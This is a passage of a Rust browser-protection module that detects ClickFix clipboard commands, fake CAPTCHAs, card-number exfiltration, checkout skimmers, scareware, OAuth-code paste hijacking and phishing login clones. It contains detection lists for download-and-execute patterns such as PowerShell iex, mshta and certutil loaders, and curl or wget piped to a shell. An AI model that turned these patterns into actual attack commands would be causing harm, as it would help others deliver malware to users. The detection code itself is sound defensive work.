//! Pure-Rust, `wasm32-unknown-unknown`-ready ClickFix clipboard guard, fake-CAPTCHA DOM
//! detector, Luhn card-exfiltration matcher, and obfuscated checkout-script inspector.
//!
//! Zero C dependencies, zero network calls, zero persistent storage of card numbers.

use base64::Engine as _;
use serde::{Deserialize, Serialize};
use unicode_normalization::UnicodeNormalization;

use crate::reputation::PlainAlert;

/// Severity verdict for a clipboard write intercepted in the browser.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ClipboardVerdict {
    Allow,
    Block,
}

/// Result of inspecting text a website attempted to write to the user's clipboard.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ClipboardAssessment {
    pub verdict: ClipboardVerdict,
    pub reasons: Vec<String>,
    pub alert: Option<PlainAlert>,
}

/// Maximum input bytes analyzed in browser Wasm to stay strictly sub-millisecond.
const MAX_CLIPBOARD_BYTES: usize = 32 * 1024;
const MAX_SCRIPT_BYTES: usize = 128 * 1024;

/// Inspect text that a website is attempting to place on the user's clipboard.
///
/// Targets ClickFix / FileFix attack chains (PowerShell download-and-execute, `mshta`/`msiexec`
/// remote loaders, `curl`/`wget` piped to a shell, encoded PowerShell payloads, LOLBins fetching
/// URLs) while staying quiet on normal prose, URLs, and developer commands that don't execute
/// remote payloads.
pub fn inspect_clipboard_text(raw: &str) -> ClipboardAssessment {
    let bounded = truncate_utf8(raw, MAX_CLIPBOARD_BYTES);
    let cleaned = unfold_obfuscated_command(bounded);
    let lower = cleaned.to_ascii_lowercase();

    let mut reasons = Vec::new();

    // 1. PowerShell encoded command (`-enc`, `-encodedcommand`, `-ec`, `-e <base64>`)
    if has_powershell_marker(&lower) {
        if let Some(decoded) = extract_powershell_encoded_command(&cleaned) {
            let dec_lower = decoded.to_ascii_lowercase();
            if has_download_marker(&dec_lower)
                || has_exec_marker(&dec_lower)
                || contains_url_or_ip(&dec_lower)
            {
                reasons.push("powershell_encoded_download_exec".to_string());
            } else if decoded.len() >= 16 {
                reasons.push("powershell_encoded_command".to_string());
            }
        }
        if (has_download_marker(&lower) && has_exec_marker(&lower))
            || (contains_url_or_ip(&lower) && has_download_marker(&lower))
            || (lower.contains("-w h") || lower.contains("windowstyle hidden"))
                && (has_download_marker(&lower) || has_exec_marker(&lower))
        {
            reasons.push("powershell_download_and_execute".to_string());
        }
    }

    // 2. Windows LOLBins fetching remote URL/UNC/IP payloads (`mshta`, `msiexec`, `rundll32`,
    //    `certutil`, `bitsadmin`, `regsvr32`, `conhost --headless`, `forfiles`, `finger`)
    if has_lolbin_remote_exec(&lower) {
        reasons.push("windows_lolbin_remote_loader".to_string());
    }

    // 3. Unix/macOS download-and-pipe-to-shell (`curl`/`wget` ... `| sh`/`bash`/`zsh`/`osascript`/`python`)
    if has_unix_download_and_exec(&lower) {
        reasons.push("unix_download_and_execute".to_string());
    }

    // 4. Base64 decode piped straight into a shell interpreter (`base64 -d | sh` / `bash`)
    if (lower.contains("base64 -d") || lower.contains("base64 --decode") || lower.contains("base64 -D"))
        && has_pipe_to_shell(&lower)
    {
        reasons.push("base64_decode_pipe_shell".to_string());
    }

    // 5. ClickFix trailing decoy comment (`# ✓ I am not a robot` / `# Verify` / `# Ray ID`)
    //    combined with any shell launcher (`powershell`, `cmd`, `mshta`, `curl`, `bash`, `/bin/sh`)
    if has_clickfix_comment_lure(&lower)
        && (has_powershell_marker(&lower)
            || lower.contains("mshta")
            || lower.contains("cmd ")
            || lower.contains("cmd/")
            || lower.contains("curl ")
            || lower.contains("wget ")
            || lower.contains("msiexec"))
    {
        reasons.push("clickfix_lure_comment_in_command".to_string());
    }

    if reasons.is_empty() {
        return ClipboardAssessment {
            verdict: ClipboardVerdict::Allow,
            reasons,
            alert: None,
        };
    }

    ClipboardAssessment {
        verdict: ClipboardVerdict::Block,
        reasons: reasons.clone(),
        alert: Some(PlainAlert {
            title: "Stop — This website tried to copy a hidden attack command".to_string(),
            summary: "Real websites never ask you to press Win+R or paste commands into a terminal to verify you are human. Hearth blocked it so nothing was copied.".to_string(),
            action: "Close this tab. You do not need to run any command.".to_string(),
            technical_detail: format!("clickfix_rules={}", reasons.join(",")),
        }),
    }
}

/// Detect visual Fake-CAPTCHA / ClickFix overlay text in the DOM *before* the user clicks Copy.
///
/// Requires BOTH a verification/fix lure phrase AND explicit OS command-execution keystroke
/// instructions (`Win+R`, `Windows + R`, `Ctrl+V` + `Enter`, `PowerShell`, `Terminal`).
/// Real CAPTCHAs (Turnstile, reCAPTCHA, hCaptcha) never instruct users to open Run/Terminal.
pub fn inspect_fake_captcha_dom(visible_text: &str) -> bool {
    let lower = truncate_utf8(visible_text, 16 * 1024).to_ascii_lowercase();

    let has_lure = [
        "verify you are human",
        "i am not a robot",
        "i'm not a robot",
        "human verification",
        "verification steps",
        "complete verification",
        "fix this error",
        "browser update required",
        "cloudflare ray id",
        "recaptcha verification",
    ]
    .iter()
    .any(|p| lower.contains(p));

    if !has_lure {
        return false;
    }

    let has_win_r = lower.contains("win + r")
        || lower.contains("win+r")
        || lower.contains("windows + r")
        || lower.contains("windows+r")
        || lower.contains("windows key + r")
        || lower.contains("⊞ + r")
        || lower.contains("⊞+r");

    let has_paste_and_run = (lower.contains("ctrl + v")
        || lower.contains("ctrl+v")
        || lower.contains("command + v")
        || lower.contains("cmd + v"))
        && (lower.contains("press enter")
            || lower.contains("hit enter")
            || lower.contains("click ok")
            || lower.contains("terminal")
            || lower.contains("powershell")
            || lower.contains("address bar"));

    let has_filefix = (lower.contains("ctrl + l") || lower.contains("ctrl+l"))
        && (lower.contains("ctrl + v") || lower.contains("ctrl+v"))
        && lower.contains("file explorer");

    has_win_r || has_paste_and_run || has_filefix
}

/// How a card number was encoded inside an intercepted outbound request payload.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum CardLeakEncoding {
    Plain,
    CompactDigits,
    Reversed,
    Base64,
    Hex,
}

/// Validate a payment card number (13–19 ASCII digits) using the Luhn checksum.
pub fn luhn_valid(raw: &str) -> bool {
    let digits: Vec<u32> = raw
        .bytes()
        .filter(|b| b.is_ascii_digit())
        .map(|b| (b - b'0') as u32)
        .collect();
    if !(13..=19).contains(&digits.len()) {
        return false;
    }
    // Reject trivial repeated sequences like 0000000000000000
    if digits.iter().all(|&d| d == digits[0]) {
        return false;
    }
    let mut sum = 0u32;
    let mut double = false;
    for &d in digits.iter().rev() {
        let mut v = d;
        if double {
            v *= 2;
            if v > 9 {
                v -= 9;
            }
        }
        sum += v;
        double = !double;
    }
    sum % 10 == 0
}

/// Check whether an outbound request payload (URL query, POST body, Beacon, WebSocket frame)
/// contains `card_digits` in plain, separator-stripped, reversed, Base64, or hex encoding.
///
/// Operates strictly in volatile memory — callers must never persist or log `card_digits`.
pub fn payload_contains_card(payload: &str, card_digits: &str) -> Option<CardLeakEncoding> {
    let digits: String = card_digits
        .chars()
        .filter(|c| c.is_ascii_digit())
        .collect();
    if !(13..=19).contains(&digits.len()) || !luhn_valid(&digits) {
        return None;
    }
    let bounded = truncate_utf8(payload, 256 * 1024);

    // 1. Exact plaintext match
    if bounded.contains(&digits) {
        return Some(CardLeakEncoding::Plain);
    }

    // 2. Digit-only match (catches `4111-1111-1111-1111`, `4111%201111%201111%201111`, JSON splits)
    let compact: String = bounded.chars().filter(|c| c.is_ascii_digit()).collect();
    if compact.contains(&digits) {
        return Some(CardLeakEncoding::CompactDigits);
    }

    // 3. Reversed digits
    let rev: String = digits.chars().rev().collect();
    if bounded.contains(&rev) || compact.contains(&rev) {
        return Some(CardLeakEncoding::Reversed);
    }

    // 4. Base64-encoded card number (standard + URL-safe, trimmed of '=' padding, plus shifted offsets)
    let b64_std = base64::engine::general_purpose::STANDARD_NO_PAD.encode(digits.as_bytes());
    let b64_url = base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(digits.as_bytes());
    if bounded.contains(&b64_std) || bounded.contains(&b64_url) {
        return Some(CardLeakEncoding::Base64);
    }
    // Check base64-decoded chunks inside payload (catches `btoa(JSON.stringify({cc: "..."}))`)
    if decode_embedded_base64_contains(bounded, &digits) {
        return Some(CardLeakEncoding::Base64);
    }

    // 5. Lowercase/uppercase hex encoding of ASCII card digits
    let hex_lower: String = digits.bytes().map(|b| format!("{b:02x}")).collect();
    if bounded.to_ascii_lowercase().contains(&hex_lower) {
        return Some(CardLeakEncoding::Hex);
    }

    None
}

/// Assessment of a dynamically loaded or inline script on a checkout page.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScriptAssessment {
    pub suspicious: bool,
    pub reasons: Vec<String>,
}

/// Detect obfuscated Magecart-style checkout skimmer scripts including modern 2026 crews:
/// - Classic obfuscated card scrapers (`fromCharCode` / `atob` / hex arrays + inputs + HTTP sink)
/// - WebRTC skimmers (`KghRtc` / `RTCGnaw`: `RTCPeerConnection` / `createDataChannel` / `turn:` on checkouts)
/// - Blockchain smart-contract loaders (`RTCGnaw`: `eth_call` / BNB / Sepolia / Polygon RPC + `eval`/`Function`)
/// - Encrypted card harvesters (`CompatSkim` / `Payhijack`: `crypto.subtle` / RSA / AES + card inputs)
pub fn inspect_checkout_script(script_body: &str) -> ScriptAssessment {
    let lower = truncate_utf8(script_body, MAX_SCRIPT_BYTES).to_ascii_lowercase();
    let mut reasons = Vec::new();

    let has_obfuscation = lower.contains("fromcharcode")
        || (lower.contains("atob(") && (lower.contains("eval(") || lower.contains("function(")))
        || lower.matches("\\x").count() >= 16
        || lower.matches("\\u00").count() >= 12;

    let has_card_scraping = [
        "cc-number",
        "cc-csc",
        "cardnumber",
        "card_number",
        "cvv",
        "cvc",
        "queryselectorall('input",
        "queryselectorall(\"input",
        "getelementsbytagname('input",
        "getelementsbytagname(\"input",
    ]
    .iter()
    .any(|k| lower.contains(k));

    let has_exfil_sink = lower.contains("fetch(")
        || lower.contains("xmlhttprequest")
        || lower.contains("sendbeacon(")
        || lower.contains("new image(")
        || lower.contains("new websocket(")
        || lower.contains("new eventsource(")
        || lower.contains("rtcpeerconnection");

    let has_webrtc = lower.contains("rtcpeerconnection")
        || lower.contains("createdatachannel")
        || (lower.contains("iceservers") && (lower.contains("turn:") || lower.contains("stun:")));

    let has_blockchain_rpc = lower.contains("eth_call")
        || lower.contains("eth_getstorageat")
        || lower.contains("bsc-dataseed")
        || lower.contains("polygon-rpc")
        || lower.contains("sepolia");

    let has_crypto_api = lower.contains("crypto.subtle")
        || lower.contains("subtle.encrypt")
        || lower.contains("rsa-oaep")
        || lower.contains("aes-gcm");

    if has_webrtc && (has_card_scraping || has_obfuscation || lower.contains("turn:")) {
        reasons.push("webrtc_checkout_skimmer_pattern".to_string());
    }
    if has_blockchain_rpc
        && (has_obfuscation
            || lower.contains("eval(")
            || lower.contains("new function")
            || lower.contains("document.createelement"))
    {
        reasons.push("blockchain_smart_contract_skimmer_loader".to_string());
    }
    if has_crypto_api && has_card_scraping && has_exfil_sink {
        reasons.push("encrypted_card_harvester_pattern".to_string());
    }
    if has_obfuscation && has_card_scraping && has_exfil_sink {
        reasons.push("obfuscated_card_scraper_with_exfil".to_string());
    } else if has_obfuscation && has_exfil_sink && lower.contains("document.cookie") {
        reasons.push("obfuscated_cookie_exfil_on_checkout".to_string());
    }

    ScriptAssessment {
        suspicious: !reasons.is_empty(),
        reasons,
    }
}

/// Detect whether a checkout POST/Beacon/WebSocket payload contains a high-entropy encrypted or
/// Base64/hex-encoded ciphertext blob (>= 64 chars) characteristic of encrypted card skimmers
/// (`CompatSkim` / `Payhijack` / `HexMage` / `VaultSkim` using RSA/AES/XOR).
pub fn is_high_entropy_ciphertext_blob(payload: &str) -> bool {
    let bounded = truncate_utf8(payload, 65_536);
    for raw_tok in bounded.split(|c: char| {
        !(c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '=' || c == '-' || c == '_')
    }) {
        let tok = raw_tok
            .split_once('=')
            .map(|(_, v)| v)
            .unwrap_or(raw_tok)
            .trim_end_matches('=');
        if tok.len() < 64 {
            continue;
        }
        // Check pure hex blob (>= 64 hex chars = >= 32 bytes ciphertext)
        let is_hex = tok.len() >= 64
            && tok.len() % 2 == 0
            && tok.bytes().all(|b| b.is_ascii_hexdigit());
        if is_hex && shannon_entropy(tok.as_bytes()) >= 3.4 {
            return true;
        }
        // Check Base64 / URL-safe Base64 high-entropy ciphertext blob (>= 64 chars = >= 48 bytes)
        let is_b64_chars = tok
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'-' | b'_'));
        let has_mixed_case =
            tok.bytes().any(|b| b.is_ascii_uppercase()) && tok.bytes().any(|b| b.is_ascii_lowercase());
        let has_digit = tok.bytes().any(|b| b.is_ascii_digit());
        if is_b64_chars && has_mixed_case && has_digit && shannon_entropy(tok.as_bytes()) >= 4.4 {
            return true;
        }
    }
    false
}

fn shannon_entropy(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut counts = [0u32; 256];
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut ent = 0.0f64;
    for &c in &counts {
        if c > 0 {
            let p = c as f64 / len;
            ent -= p * p.log2();
        }
    }
    ent
}

fn unfold_obfuscated_command(input: &str) -> String {
    // Strip invisible/zero-width/bidi/Unicode tag characters, NFKC normalize, and collapse
    // Windows cmd caret (`^`) and PowerShell backtick (`` ` ``) string-splitting obfuscation.
    let stripped: String = input
        .chars()
        .filter(|&c| {
            !matches!(
                c,
                '\u{200B}'..='\u{200F}'
                    | '\u{202A}'..='\u{202E}'
                    | '\u{2060}'..='\u{206F}'
                    | '\u{FEFF}'
                    | '\u{E0000}'..='\u{E007F}'
            )
        })
        .collect();
    let nfkc: String = stripped.nfkc().collect();

    // Remove obfuscation carets/backticks placed between alphanumeric characters (e.g. `p^o^w^e^r^s^h^e^l^l`, `i`e`x`).
    let chars: Vec<char> = nfkc.chars().collect();
    let mut out = String::with_capacity(nfkc.len());
    for (i, &c) in chars.iter().enumerate() {
        if (c == '^' || c == '`')
            && i > 0
            && i + 1 < chars.len()
            && chars[i - 1].is_ascii_alphabetic()
            && chars[i + 1].is_ascii_alphabetic()
        {
            continue;
        }
        out.push(c);
    }
    out
}

fn has_powershell_marker(lower: &str) -> bool {
    lower.contains("powershell")
        || lower.contains("pwsh")
        || lower.contains("iwr ")
        || lower.contains("irm ")
        || lower.contains("invoke-restmethod")
        || lower.contains("invoke-webrequest")
        || lower.contains("new-object net.webclient")
        || lower.contains("system.net.webclient")
}

fn has_download_marker(lower: &str) -> bool {
    [
        "iwr ",
        "irm ",
        "invoke-webrequest",
        "invoke-restmethod",
        "downloadstring",
        "downloadfile",
        "downloaddata",
        "start-bitstransfer",
        "curl ",
        "wget ",
    ]
    .iter()
    .any(|m| lower.contains(m))
}

fn has_exec_marker(lower: &str) -> bool {
    [
        "| iex",
        "|iex",
        "iex(",
        "iex (",
        "invoke-expression",
        "| sh",
        "|sh",
        "| bash",
        "|bash",
        "start-process",
        "saps ",
    ]
    .iter()
    .any(|m| lower.contains(m))
}

fn has_pipe_to_shell(lower: &str) -> bool {
    for seg in lower.split('|').skip(1) {
        let cmd = seg.trim_start();
        if cmd == "sh"
            || cmd.starts_with("sh ")
            || cmd == "bash"
            || cmd.starts_with("bash ")
            || cmd == "zsh"
            || cmd.starts_with("zsh ")
            || cmd.starts_with("/bin/sh")
            || cmd.starts_with("/bin/bash")
            || cmd.starts_with("sudo sh")
            || cmd.starts_with("sudo bash")
            || cmd.starts_with("osascript")
            || cmd.starts_with("python")
            || cmd.starts_with("perl")
        {
            // Avoid flagging `curl api | python3 parse.py` (local script file passed as arg)
            if (cmd.starts_with("python") || cmd.starts_with("perl"))
                && !cmd.contains(" -c ")
                && !cmd.contains(" -e ")
                && !cmd.ends_with(" -")
                && cmd.split_whitespace().count() > 1
            {
                continue;
            }
            return true;
        }
    }
    false
}

fn has_unix_download_and_exec(lower: &str) -> bool {
    let has_dl = lower.contains("curl ") || lower.contains("wget ");
    if !has_dl {
        return false;
    }
    if has_pipe_to_shell(lower) {
        return true;
    }
    // `curl -o /tmp/a http://... && chmod +x /tmp/a && /tmp/a` or `; sh a`
    let has_chain = lower.contains("&&") || lower.contains(';');
    let has_exec = lower.contains("chmod +x")
        || lower.contains("; sh ")
        || lower.contains("&& sh ")
        || lower.contains("; bash ")
        || lower.contains("&& bash ");
    has_chain && has_exec && contains_url_or_ip(lower)
}

fn has_lolbin_remote_exec(lower: &str) -> bool {
    let has_remote = contains_url_or_ip(lower) || lower.contains("\\\\");
    if !has_remote {
        return false;
    }
    let lolbins = [
        "mshta ",
        "mshta.exe",
        "msiexec ",
        "msiexec.exe",
        "rundll32 ",
        "certutil ",
        "bitsadmin ",
        "regsvr32 ",
        "wscript ",
        "cscript ",
        "finger ",
    ];
    lolbins.iter().any(|b| lower.contains(b))
}

fn has_clickfix_comment_lure(lower: &str) -> bool {
    let has_comment = lower.contains('#') || lower.contains("::") || lower.contains("rem ");
    if !has_comment {
        return false;
    }
    [
        "i am not a robot",
        "i'm not a robot",
        "verify you are human",
        "human verification",
        "captcha",
        "ray id",
        "cloudflare",
        "verification id",
    ]
    .iter()
    .any(|p| lower.contains(p))
}

fn contains_url_or_ip(lower: &str) -> bool {
    if lower.contains("http://") || lower.contains("https://") || lower.contains("ftp://") {
        return true;
    }
    // Quick dotted-quad IPv4 check
    for tok in lower.split(|c: char| !c.is_ascii_digit() && c != '.') {
        let parts: Vec<&str> = tok.split('.').collect();
        if parts.len() == 4 && parts.iter().all(|p| p.parse::<u8>().is_ok()) {
            return true;
        }
    }
    false
}

fn extract_powershell_encoded_command(cleaned: &str) -> Option<String> {
    let tokens: Vec<&str> = cleaned.split_whitespace().collect();
    for i in 0..tokens.len() {
        let flag = tokens[i].to_ascii_lowercase();
        let is_enc_flag = matches!(
            flag.as_str(),
            "-e" | "-ec"
                | "-en"
                | "-enc"
                | "-enco"
                | "-encodedcommand"
                | "/e"
                | "/ec"
                | "/enc"
                | "/encodedcommand"
        );
        if is_enc_flag && i + 1 < tokens.len() {
            let b64 = tokens[i + 1].trim_matches(|c| c == '"' || c == '\'');
            if b64.len() >= 12 {
                if let Ok(bytes) = base64::engine::general_purpose::STANDARD.decode(b64) {
                    // PowerShell `-EncodedCommand` is UTF-16LE
                    if bytes.len() >= 4 && bytes.len() % 2 == 0 {
                        let u16s: Vec<u16> = bytes
                            .chunks_exact(2)
                            .map(|c| u16::from_le_bytes([c[0], c[1]]))
                            .collect();
                        if let Ok(s) = String::from_utf16(&u16s) {
                            if s.chars().filter(|c| c.is_ascii_graphic() || c.is_whitespace()).count()
                                * 2
                                >= s.len()
                            {
                                return Some(s);
                            }
                        }
                    }
                    if let Ok(s) = String::from_utf8(bytes) {
                        return Some(s);
                    }
                }
            }
        }
    }
    None
}

fn decode_embedded_base64_contains(payload: &str, card_digits: &str) -> bool {
    let try_decode = |cand: &str| -> bool {
        let trimmed = cand.trim_end_matches('=');
        if trimmed.len() < 16 || trimmed.len() > 8192 {
            return false;
        }
        let decoded = base64::engine::general_purpose::STANDARD_NO_PAD
            .decode(trimmed)
            .or_else(|_| base64::engine::general_purpose::URL_SAFE_NO_PAD.decode(trimmed));
        if let Ok(bytes) = decoded {
            if let Ok(s) = std::str::from_utf8(&bytes) {
                let digits: String = s.chars().filter(|c| c.is_ascii_digit()).collect();
                if digits.contains(card_digits) {
                    return true;
                }
            }
        }
        false
    };

    for tok in payload.split(|c: char| {
        !(c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '=' || c == '-' || c == '_')
    }) {
        if try_decode(tok) {
            return true;
        }
        // Handle `key=<base64>` query/form parameters where '=' is the separator.
        if let Some((_, val)) = tok.split_once('=') {
            if try_decode(val) {
                return true;
            }
        }
    }
    false
}

fn truncate_utf8(s: &str, max_bytes: usize) -> &str {
    if s.len() <= max_bytes {
        return s;
    }
    let mut end = max_bytes;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

/// Verdict of inspecting a webpage for fullscreen/audio tech-support scareware ("browlock").
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScarewareAssessment {
    pub blocked: bool,
    pub reasons: Vec<String>,
    pub alert: Option<PlainAlert>,
}

/// Verdict of inspecting a pasted string for ConsentFix OAuth authorization-code hijacking.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ConsentFixAssessment {
    pub blocked: bool,
    pub reasons: Vec<String>,
    pub alert: Option<PlainAlert>,
}

fn extract_url_host_lower(raw_url: &str) -> Option<String> {
    let after_scheme = raw_url
        .trim()
        .strip_prefix("https://")
        .or_else(|| raw_url.trim().strip_prefix("http://"))?;
    let authority = after_scheme.split(['/', '?', '#']).next()?;
    let host_port = authority.rsplit('@').next()?;
    let host = if let Some(h) = host_port.strip_prefix('[') {
        h.split(']').next()?
    } else {
        host_port.split(':').next()?
    };
    let lower = host.trim_end_matches('.').to_ascii_lowercase();
    if lower.is_empty() { None } else { Some(lower) }
}

fn is_official_support_host(host: &str) -> bool {
    const OFFICIAL: &[&str] = &[
        "microsoft.com",
        "apple.com",
        "google.com",
        "mozilla.org",
        "github.com",
        "wikipedia.org",
        "tirion.tools",
    ];
    OFFICIAL
        .iter()
        .any(|&d| host == d || host.ends_with(&format!(".{d}")))
}

fn contains_toll_free_or_support_phone(lower: &str) -> bool {
    // Check North American toll-free prefixes (800/888/877/866/855/844/833) with digits following
    let bytes = lower.as_bytes();
    for i in 0..bytes.len() {
        if bytes[i] == b'8' && i + 2 < bytes.len() {
            let prefix = &lower[i..i + 3];
            if matches!(prefix, "800" | "888" | "877" | "866" | "855" | "844" | "833") {
                // Ensure it is not part of a longer number (like 18000000) unless preceded by 1/-/(/space/+
                let ok_before = i == 0
                    || matches!(bytes[i - 1], b' ' | b'-' | b'(' | b'+' | b'.' | b'\n' | b'\t')
                    || (bytes[i - 1] == b'1'
                        && (i == 1 || !bytes[i - 2].is_ascii_digit()));
                if ok_before {
                    // Require at least 7 more digits within the next 14 chars
                    let tail = &lower[i + 3..lower.len().min(i + 17)];
                    let digit_count = tail.bytes().filter(|b| b.is_ascii_digit()).count();
                    if digit_count >= 7 {
                        return true;
                    }
                }
            }
        }
    }
    lower.contains("call microsoft support")
        || lower.contains("call apple support")
        || lower.contains("call windows support")
        || lower.contains("call toll free")
        || lower.contains("call toll-free")
}

/// Detect fullscreen/keyboard-lock/audio-siren tech-support scareware ("browlock") pages.
///
/// Never flags official vendor domains (`microsoft.com`, `apple.com`, `google.com`) or
/// ordinary articles without urgent fake-infection language paired with trap APIs or phone numbers.
pub fn inspect_scareware_page(
    page_url: &str,
    visible_text: &str,
    has_fullscreen_attempt: bool,
    has_keyboard_lock_attempt: bool,
    has_audio_siren: bool,
) -> ScarewareAssessment {
    if let Some(host) = extract_url_host_lower(page_url) {
        if is_official_support_host(&host) {
            return ScarewareAssessment {
                blocked: false,
                reasons: Vec::new(),
                alert: None,
            };
        }
    }

    let bounded = truncate_utf8(visible_text, 16 * 1024);
    let lower = bounded.to_ascii_lowercase();

    let has_brand_impersonation = [
        "windows defender",
        "microsoft defender",
        "windows security alert",
        "microsoft support",
        "apple security alert",
        "apple support",
        "defender smartscreen",
        "mcafee security alert",
        "norton security alert",
        "geek squad",
        "tirion hearth",
        "hearth security",
        "hearth support",
        "tirion support",
    ]
    .iter()
    .any(|m| lower.contains(m));

    let has_panic_infection_claim = [
        "trojan spyware",
        "computer has been blocked",
        "pc has been blocked",
        "pc is infected",
        "computer is infected",
        "do not restart",
        "do not shut down",
        "error code: 0x",
        "error # dw6vb",
        "access to this pc has been blocked",
        "your ip address was used without",
        "financial data at risk",
        "call support immediately",
    ]
    .iter()
    .any(|m| lower.contains(m));

    let has_phone = contains_toll_free_or_support_phone(&lower);
    let has_trap_api = has_fullscreen_attempt || has_keyboard_lock_attempt || has_audio_siren;

    let mut reasons = Vec::new();
    if has_brand_impersonation {
        reasons.push("fake_tech_support_brand".to_string());
    }
    if has_panic_infection_claim {
        reasons.push("fake_infection_panic_lure".to_string());
    }
    if has_phone {
        reasons.push("scam_support_phone_number".to_string());
    }
    if has_fullscreen_attempt {
        reasons.push("forced_fullscreen_trap".to_string());
    }
    if has_keyboard_lock_attempt {
        reasons.push("keyboard_lock_trap".to_string());
    }
    if has_audio_siren {
        reasons.push("alarm_audio_siren".to_string());
    }

    // Require BOTH scareware text semantics AND either a phone lure or browser-lock API trap
    // so normal cybersecurity blog posts never false-positive.
    let blocked = (has_brand_impersonation && has_panic_infection_claim && (has_phone || has_trap_api))
        || (has_panic_infection_claim && has_phone && has_trap_api);

    let alert = if blocked {
        Some(PlainAlert {
            title: "Fake virus alarm stopped".to_string(),
            summary: "Your computer is NOT infected. This website tried to lock your screen and scare you into calling a fake tech-support scammer. Real Hearth alerts never show a phone number or ask for remote access.".to_string(),
            action: "Do NOT call any phone number shown on this page or install remote-control apps. You can safely close this tab.".to_string(),
            technical_detail: format!("scareware_signals={}", reasons.join(",")),
        })
    } else {
        None
    };

    ScarewareAssessment {
        blocked,
        reasons,
        alert,
    }
}

/// Detect ConsentFix / OAuth authorization-code paste-back attacks.
///
/// In ConsentFix campaigns, victims are directed to sign into a real Microsoft/Google OAuth
/// URL (such as Azure CLI) that redirects to `http://localhost:<port>/?code=...` (an error
/// page in the browser), then told to copy that address bar URL and paste it back into the
/// attacker's site — handing over an authenticated session that bypasses MFA and Passkeys.
pub fn inspect_consentfix_paste(pasted_text: &str, target_page_url: &str) -> ConsentFixAssessment {
    let trimmed = pasted_text.trim();
    if trimmed.len() < 20 || trimmed.len() > 8192 {
        return ConsentFixAssessment {
            blocked: false,
            reasons: Vec::new(),
            alert: None,
        };
    }

    // Never interfere if the user is pasting into localhost/127.0.0.1 (local dev tools)
    // or official Microsoft/Google/GitHub identity portals.
    if let Some(target_host) = extract_url_host_lower(target_page_url) {
        if target_host == "localhost"
            || target_host == "127.0.0.1"
            || target_host == "::1"
            || target_host == "login.microsoftonline.com"
            || target_host == "accounts.google.com"
            || target_host == "github.com"
        {
            return ConsentFixAssessment {
                blocked: false,
                reasons: Vec::new(),
                alert: None,
            };
        }
    }

    let lower = trimmed.to_ascii_lowercase();
    let is_localhost_url = lower.starts_with("http://localhost")
        || lower.starts_with("https://localhost")
        || lower.starts_with("http://127.0.0.1")
        || lower.starts_with("https://127.0.0.1")
        || lower.starts_with("http://[::1]");
    let is_native_oauth_url = lower.starts_with("https://login.microsoftonline.com/common/oauth2/nativeclient")
        || lower.starts_with("ms-appx-web://")
        || lower.starts_with("urn:ietf:wg:oauth");

    let has_oauth_code = (lower.contains("?code=") || lower.contains("&code="))
        && (lower.contains("session_state=")
            || lower.contains("state=")
            || lower.contains("scope=")
            || lower.contains("code=0.a")
            || lower.contains("code=4/0"));

    // Also catch bare Microsoft Entra / Google OAuth authorization code tokens pasted directly
    let looks_like_raw_entra_auth_code = trimmed.starts_with("0.A")
        && trimmed.len() >= 120
        && trimmed.contains('.')
        && trimmed
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.'));
    let looks_like_raw_google_auth_code = trimmed.starts_with("4/0A")
        && trimmed.len() >= 48
        && trimmed
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'/'));

    let mut reasons = Vec::new();
    if is_localhost_url && has_oauth_code {
        reasons.push("localhost_oauth_redirect_code".to_string());
    }
    if is_native_oauth_url && has_oauth_code {
        reasons.push("nativeclient_oauth_redirect_code".to_string());
    }
    if looks_like_raw_entra_auth_code {
        reasons.push("raw_microsoft_oauth_auth_code".to_string());
    }
    if looks_like_raw_google_auth_code {
        reasons.push("raw_google_oauth_auth_code".to_string());
    }

    let blocked = !reasons.is_empty();
    let alert = if blocked {
        Some(PlainAlert {
            title: "Blocked an account sign-in key paste (ConsentFix)".to_string(),
            summary: "You were about to paste a secret sign-in authorization link into an untrusted website. Sharing that link lets attackers enter your account even if you use two-factor authentication or a Passkey.".to_string(),
            action: "Do not paste this link into any website. Close this tab immediately.".to_string(),
            technical_detail: format!("consentfix_signals={}", reasons.join(",")),
        })
    } else {
        None
    };

    ConsentFixAssessment {
        blocked,
        reasons,
        alert,
    }
}

/// Assessment result for Adversary-in-the-Middle (AiTM) reverse-proxy login clones
/// (such as Evilginx / Tycoon2FA phishing pages mimicking Microsoft, Google, Apple, Okta, or PayPal).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AitmAssessment {
    pub blocked: bool,
    pub impersonated_provider: Option<String>,
    pub reasons: Vec<String>,
    pub alert: Option<PlainAlert>,
}

/// Detect AiTM reverse-proxy login clones hosting major identity-provider sign-in or MFA prompts
/// on an unofficial domain (verified strictly via eTLD+1 Public Suffix List, never substring checks).
pub fn inspect_aitm_login_page(
    page_url: &str,
    page_title: &str,
    visible_text: &str,
    has_password_input: bool,
    has_otp_or_mfa_prompt: bool,
) -> AitmAssessment {
    if !has_password_input && !has_otp_or_mfa_prompt {
        return AitmAssessment {
            blocked: false,
            impersonated_provider: None,
            reasons: Vec::new(),
            alert: None,
        };
    }

    let Some(host) = extract_url_host_lower(page_url) else {
        return AitmAssessment {
            blocked: false,
            impersonated_provider: None,
            reasons: Vec::new(),
            alert: None,
        };
    };
    if host == "localhost" || host == "127.0.0.1" || host == "::1" {
        return AitmAssessment {
            blocked: false,
            impersonated_provider: None,
            reasons: Vec::new(),
            alert: None,
        };
    }

    let reg_domain = crate::embedded_psl().registrable(&host);

    let combined = format!(
        "{}\n{}",
